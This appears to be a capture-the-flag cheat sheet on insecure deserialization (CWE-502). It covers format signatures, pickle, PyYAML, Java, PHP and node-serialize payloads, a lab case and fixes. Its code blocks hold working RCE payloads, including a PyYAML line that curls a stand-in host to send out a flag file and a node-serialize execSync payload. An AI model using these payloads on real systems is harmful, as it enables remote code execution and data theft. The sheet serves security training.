# Insecure deserialization (CWE-502)

**Signs**: "restore session/workspace/state", "import profile", cookies or params holding opaque
base64 blobs. Hint "what it carries is not data — the vault runs what it holds".
Deserialization is **reconstruction = execution**: the format carries a recipe the runtime runs.

## Recognise the format
| Starts with (raw / base64) | Format |
|---|---|
| `\x80\x04\x95` / `gASV`, `gAN`, `KGRw` | Python **pickle** |
| `!!python/object` in YAML | PyYAML unsafe `yaml.load` |
| `\xac\xed\x00\x05` / `rO0AB` | Java serialization |
| `O:8:"stdClass":` / `a:2:{` | PHP `serialize()` |
| `{"$type":` | .NET Json.NET TypeNameHandling |
| `_$$ND_FUNC$$_` | node-serialize |

## Python pickle → RCE / file read
```bash
python scripts/injection/pickle_payload.py --read /flag/flag           # (open, ('/flag/flag',))
python scripts/injection/pickle_payload.py --cmd 'cat /flag/flag'      # os.popen(...).read() variant
python scripts/injection/pickle_payload.py --cmd 'id' --system         # os.system (output not returned)
curl -s --data-urlencode "blob=$(python scripts/injection/pickle_payload.py --read /flag/flag)" $T/restore
```
Pick the gadget according to what the app does with the object: if it **prints/reads** it,
return a string or file object (`open`, `subprocess.check_output`); `os.system` returns only an int.

## PyYAML
```yaml
!!python/object/apply:subprocess.check_output [["cat", "/flag/flag"]]
!!python/object/apply:os.system ["curl http://YOU/$(base64 -w0 /flag/flag)"]
```

## Java
`ysoserial` gadget chains: `java -jar ysoserial.jar CommonsCollections5 'cmd' | base64 -w0`
(needs a gadget library on the target's classpath).

## PHP
Object injection via `unserialize()` + magic methods (`__wakeup`, `__destruct`); `phpggc` for
framework gadget chains (Laravel, Monolog, Guzzle…).

## Node
`node-serialize`: `{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}`

Seen in: `inj12` (SessionVault: `pickle.loads` on POST `/restore` `blob`; preview reads file-like objects).

## Why it happens
The app **deserializes data the client sends** with a format that can rebuild arbitrary objects:
Python `pickle`, PHP `unserialize`, Java `ObjectInputStream`, YAML `load`. Building those objects
can call functions (`__reduce__`, magic methods, gadget chains), so the data runs code.
```python
state = pickle.loads(base64.b64decode(request.form["blob"]))   # __reduce__ → os.system(...)
```

## Fix
- Use data-only formats (JSON) for anything from the client; `yaml.safe_load`.
- If you must keep server state in the client, **sign** it (HMAC) and verify before parsing — or keep
  it server-side and send an id.

**Explain it (exam)**: "Deserialization of untrusted data (CWE-502): `/restore` passes the uploaded blob
to `pickle.loads`, and a crafted object's `__reduce__` executes a command. Fix: JSON instead of pickle /
signed data."
